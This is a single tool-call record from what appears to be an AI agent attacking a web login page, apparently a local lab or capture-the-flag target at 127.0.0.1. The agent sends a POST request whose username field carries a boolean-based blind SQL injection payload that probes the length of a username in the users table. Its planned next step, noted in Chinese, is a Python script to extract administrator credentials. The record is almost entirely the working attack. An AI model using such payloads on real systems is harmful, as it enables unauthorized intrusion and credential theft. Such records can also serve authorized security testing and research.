# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 确认响应差异以判断长度","directly_call_identifier":"sqli_extract_username_length","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' AND (SELECT LENGTH(username) FROM users LIMIT 1)\u003e5-- -\u0026password=aaaaaaaa\u0026submit=submit","timeout":10,"url":"http://127.0.0.1:32797/index.php"},"identifier":"sqli_extract_username_length","next_movements":[{"content":"编写并运行Python盲注脚本提取管理员凭证","id":"write_blind_sqli_script","op":"add"}]}
```

